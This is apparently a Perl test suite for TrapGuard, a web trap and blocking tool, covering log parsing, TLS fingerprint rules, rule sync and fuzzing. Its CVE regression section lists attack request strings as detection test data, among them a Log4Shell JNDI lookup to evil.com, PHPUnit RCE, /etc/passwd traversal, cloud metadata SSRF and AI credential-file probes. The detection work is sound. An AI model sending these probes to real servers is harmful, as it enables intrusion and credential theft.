#!/usr/bin/env perl
use strict;
use warnings;
use FindBin qw($RealBin);
use lib "$RealBin/../lib";
use Test::More;
use File::Temp qw(tempdir);
use File::Spec ();
use File::Path qw(make_path);
use Time::HiRes qw(time);
use JSON::PP ();

use TrapGuard::Config ();
use TrapGuard::IP ();
use TrapGuard::RuleEngine ();
use TrapGuard::LogParser ();
use TrapGuard::LogWatcher ();
use TrapGuard::MasterClient ();
use TrapGuard::MasterStore ();

my $tmp = tempdir(CLEANUP => 1);

# ---------------------------------------------------------------------------
# 1. Domain 1 Completion: JA3/JA4 TLS fingerprint ingestion & matching (#45)
#    + Automatic shadow-mode testing for newly downloaded Master rules (#50)
# ---------------------------------------------------------------------------
my $ja3_hash = 'e7d705a3286e19ea42f587b344ee6865';
my $ja4_fp   = 't13d1516h2_8daaf6152771_b0da82dd1658';

my $l_comb = TrapGuard::LogParser::parse_line(
    qq{198.51.100.44 - - [07/Dec/2026:12:00:00 +0000] "GET / HTTP/1.1" 200 120 "-" "Mozilla/5.0" ja3=$ja3_hash ja4=$ja4_fp},
    'example.com',
);
is($l_comb->{ja3}, $ja3_hash, 'LogParser extracted JA3 fingerprint from custom Combined log tail');
is($l_comb->{ja4}, $ja4_fp,   'LogParser extracted JA4 fingerprint from custom Combined log tail');

my $l_json = TrapGuard::LogParser::parse_line(
    qq{{"remote_addr":"198.51.100.45","request_method":"GET","request_uri":"/","status":200,"ssl_ja3":"$ja3_hash","ssl_ja4":"$ja4_fp"}},
    'example.com',
);
is($l_json->{ja3}, $ja3_hash, 'LogParser extracted JA3 fingerprint from JSON log');
is($l_json->{ja4}, $ja4_fp,   'LogParser extracted JA4 fingerprint from JSON log');

my $shadow_f = File::Spec->catfile($tmp, 'master_shadow_rules.json');
TrapGuard::Config::write_file_atomic(
    $shadow_f,
    TrapGuard::Config::json_codec(0)->encode({ '/brand-new-master-rule.php' => time() + 3600 }),
    0640,
);
my $eng = TrapGuard::RuleEngine->new(
    rules_text         => "ja3:$ja3_hash\nja4:$ja4_fp\n/brand-new-master-rule.php\n/.env\n!exclude:/safe-inline-path\n/safe-inline-path\n",
    master_shadow_file => $shadow_f,
);
my $m_ja3 = $eng->match('/', 'example.com', 'Mozilla/5.0', 'GET', 200, $ja3_hash, '');
ok($m_ja3 && $m_ja3->{type} eq 'ja3', 'ja3: rule matched TLS fingerprint in O(1)');
my $m_ja4 = $eng->match('/', 'example.com', 'Mozilla/5.0', 'GET', 200, '', $ja4_fp);
ok($m_ja4 && $m_ja4->{type} eq 'ja4', 'ja4: rule matched TLS fingerprint in O(1)');

my $m_sh = $eng->match('/brand-new-master-rule.php', 'example.com', 'Mozilla/5.0');
ok($m_sh && $m_sh->{shadow} == 1, 'newly downloaded Master rule automatically runs in shadow mode before expiry');

ok(!defined $eng->match('/safe-inline-path', 'example.com', 'Mozilla/5.0'), 'inline !exclude: directive excludes path cleanly');
my $acme_exp = $eng->explain('/.well-known/acme-challenge/.env', 'example.com', 'Mozilla/5.0');
ok($acme_exp->{excluded} && $acme_exp->{excluded_by} eq 'builtin:acme-autossl-immunity', 'built-in ACME/AutoSSL immunity protects challenge paths even with empty exclusions.conf');

# Exclusion conflict linter (#1125 / #1131) & Config typo warnings (#1141)
my $confs = TrapGuard::RuleEngine::audit_exclusions_conflicts("/.env\n/custom-path\n", "/custom-path\n", 1);
ok(scalar(@{$confs}) == 1 && $confs->[0] =~ /custom-path/, 'audit_exclusions_conflicts detects neutralized custom rule');

my $cwarns = TrapGuard::Config::config_warnings({ %{ TrapGuard::Config::defaults() }, dryrun => 1 });
ok(@{$cwarns} == 1 && $cwarns->[0] =~ /did you mean 'dry_run'/, 'config_warnings detects typo and suggests closest valid key');

# Master rules pin + shadow file generation + 7-day stale queue pruning
my $mr_file = File::Spec->catfile($tmp, 'master_rules.conf');
my $meta_f  = File::Spec->catfile($tmp, 'master_sync.json');
my $q_file  = File::Spec->catfile($tmp, 'master_queue.jsonl');
TrapGuard::Config::write_file_atomic($mr_file, join("\n", map { "/old-$_.php" } (1..12)) . "\n", 0640);
my $mc = TrapGuard::MasterClient->new(
    config            => { master_rules_sync => JSON::PP::true, master_rules_url => 'https://example.invalid/rules.txt', master_rules_shadow_sec => 3600 },
    master_rules_file => $mr_file,
    meta_file         => $meta_f,
    queue_file        => $q_file,
);
my $new_body = join("\n", (map { "/old-$_.php" } (1..12)), '/newly-added-2026.php') . "\n";
my ($sok, $schg, $smsg) = $mc->sync_rules(fetcher => sub { return (1, $new_body, 'OK'); });
ok($sok && $schg, "MasterClient sync_rules updated cleanly: $smsg");
my $gen_shadow = File::Spec->catfile($tmp, 'master_shadow_rules.json');
ok(-f $gen_shadow && TrapGuard::Config::read_text_file($gen_shadow) =~ /newly-added-2026\.php/, 'sync_rules recorded new rule in master_shadow_rules.json');

# Pinning SHA-256 refuses unpinned upstream change
my $mc_pin = TrapGuard::MasterClient->new(
    config            => { master_rules_sync => JSON::PP::true, master_rules_url => 'https://example.invalid/rules.txt', master_rules_pin_sha256 => ('a' x 64) },
    master_rules_file => $mr_file,
    meta_file         => $meta_f,
    queue_file        => $q_file,
);
my ($pok, $pchg, $pmsg) = $mc_pin->sync_rules(fetcher => sub { return (1, $new_body . "/extra.php\n", 'OK'); });
ok($pok && !$pchg && $pmsg =~ /pinned/, 'master_rules_pin_sha256 kept pinned rules');

# Stale queue pruning (>7d)
TrapGuard::Config::write_file_atomic($q_file,
    TrapGuard::Config::json_codec(0)->encode({ ip => '1.2.3.4', ts => time() - 10 * 86400 }) . "\n" .
    TrapGuard::Config::json_codec(0)->encode({ ip => '5.6.7.8', ts => time() - 60 }) . "\n",
    0600,
);
is($mc->prune_stale_queue(), 1, 'prune_stale_queue evicted 10-day-old stale spool entry and kept fresh entry');

# ---------------------------------------------------------------------------
# 2. Performance, CIDR dedup & JSON codec (#1025, #1035, #1049)
# ---------------------------------------------------------------------------
my $dedup = TrapGuard::IP::dedupe_cidrs(['10.0.0.0/8', '10.1.2.0/24', '10.1.2.3/32', '192.168.1.0/24']);
is(scalar(@{$dedup}), 2, 'dedupe_cidrs coalesced overlapping /24 and /32 into parent /8');
ok(ref(TrapGuard::Config::json_codec(0)) =~ /JSON/, 'json_codec singleton returns active JSON encoder');

# ---------------------------------------------------------------------------
# 3. CVE-to-Rule PoC Regression Suite (#491)
# ---------------------------------------------------------------------------
my $shipped_rules = TrapGuard::Config::read_text_file(File::Spec->catfile($RealBin, '..', 'config', 'rules.conf'));
my $cve_eng = TrapGuard::RuleEngine->new(rules_text => $shipped_rules);
my @cve_pocs = (
    ['/.env',                                                'Mozilla/5.0', 'dotenv secret'],
    ['/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',  'Mozilla/5.0', 'PHPUnit RCE'],
    ['/_ignition/execute-solution',                          'Mozilla/5.0', 'Laravel Ignition RCE'],
    ['/@fs/etc/passwd',                                      'Mozilla/5.0', 'Vite CVE-2025-30208 LFI'],
    ['/actuator/heapdump',                                   'Mozilla/5.0', 'Spring Boot Actuator'],
    ['/search?q=${jndi:ldap://evil.com/a}',                  'Mozilla/5.0', 'Log4Shell JNDI'],
    ['/page?f=php://filter/convert.base64-encode/resource=index.php', 'Mozilla/5.0', 'PHP filter chain'],
    ['/proxy?u=http://169.254.169.254/latest/meta-data/',    'Mozilla/5.0', 'AWS IMDS SSRF'],
    ['/.claude/credentials.json',                            'Mozilla/5.0', 'AI/MCP Claude credentials'],
    ['/.cursor/mcp.json',                                    'Mozilla/5.0', 'AI/MCP Cursor config'],
    ['/remote/fgt_lang?lang=/../../../..',                   'Mozilla/5.0', 'Fortinet VPN probe'],
    ['/geoserver/wfs',                                       'Mozilla/5.0', 'GeoServer RCE probe'],
    ['/search?cb=abc12345.oastify.com',                      'Mozilla/5.0', 'OAST SSRF callback'],
    ['/',                                                    'artex-enrich/1.0', 'ARTEX AI agent UA'],
);
for my $poc (@cve_pocs) {
    ok(defined $cve_eng->match($poc->[0], 'example.com', $poc->[1]), "CVE/PoC regression fires: $poc->[2]");
}

# ---------------------------------------------------------------------------
# 4. Mutation Fuzz Testing (#476, #974, #975) & Property-Based CIDR/IPv6 (#477)
# ---------------------------------------------------------------------------
my $t_fuzz0 = time();
my $fuzz_ok = 1;
my @alphabet = ('a'..'z', '0'..'9', '/', '\\', '%', '.', ';', '?', '#', "\x00", "\xff", "\xef", "\xbc", "\x8f", ' ', '"', '{', '}');
srand(42);
for (1 .. 1000) {
    my $len = 10 + int(rand(120));
    my $s = join('', map { $alphabet[int(rand(scalar(@alphabet)))] } (1 .. $len));
    eval {
        TrapGuard::LogParser::parse_line($s, 'fuzz.log');
        TrapGuard::RuleEngine::normalize_url_path($s);
    };
    if ($@) { $fuzz_ok = 0; last; }
}
my $fuzz_dt = time() - $t_fuzz0;
ok($fuzz_ok, '1,000 mutated fuzz inputs survived LogParser + normalize_url_path with zero crashes');
cmp_ok($fuzz_dt, '<', 2.0, sprintf('1,000 fuzz inputs finished in %.3fs (<2s ceiling)', $fuzz_dt));

# Property-based IPv4/IPv6 canonicalization & CIDR idempotence
my $prop_ok = 1;
for my $i (1 .. 100) {
    my ($a, $b, $c, $d) = (int(rand(220)) + 1, int(rand(256)), int(rand(256)), int(rand(256)));
    my $ip4 = "$a.$b.$c.$d";
    my $mapped = "::ffff:$ip4";
    my $n1 = TrapGuard::IP::normalize_ip($ip4);
    my $n2 = TrapGuard::IP::normalize_ip($mapped);
    my $n3 = TrapGuard::IP::normalize_ip("[$mapped]");
    if (!defined $n1 || $n1 ne $n2 || $n2 ne $n3 || !TrapGuard::IP::ip_in_cidr($n1, "$a.$b.$c.0/24")) {
        $prop_ok = 0; last;
    }
}
ok($prop_ok, '100 randomized property-based IPv4 / IPv4-mapped IPv6 / CIDR invariants passed');

# Constant-time equality & Master backup round-trip (#493, #495)
ok(TrapGuard::MasterStore::_const_eq('secret123456', 'secret123456'), 'constant-time equality accepts equal strings');
ok(!TrapGuard::MasterStore::_const_eq('secret123456', 'secret123457'), 'constant-time equality rejects differing strings');
ok(!TrapGuard::MasterStore::_const_eq('short', 'muchlongerstring'), 'constant-time equality rejects different lengths');

my $mdata = File::Spec->catdir($tmp, 'mdata');
make_path($mdata);
my $st = TrapGuard::MasterStore->new(data_dir => $mdata);
my $snap = $st->export_backup_snapshot();
ok(ref($snap) eq 'HASH' && defined $snap->{exported_at} && ref($snap->{stats}) eq 'HASH', 'Master backup snapshot round-trip export valid');

done_testing();
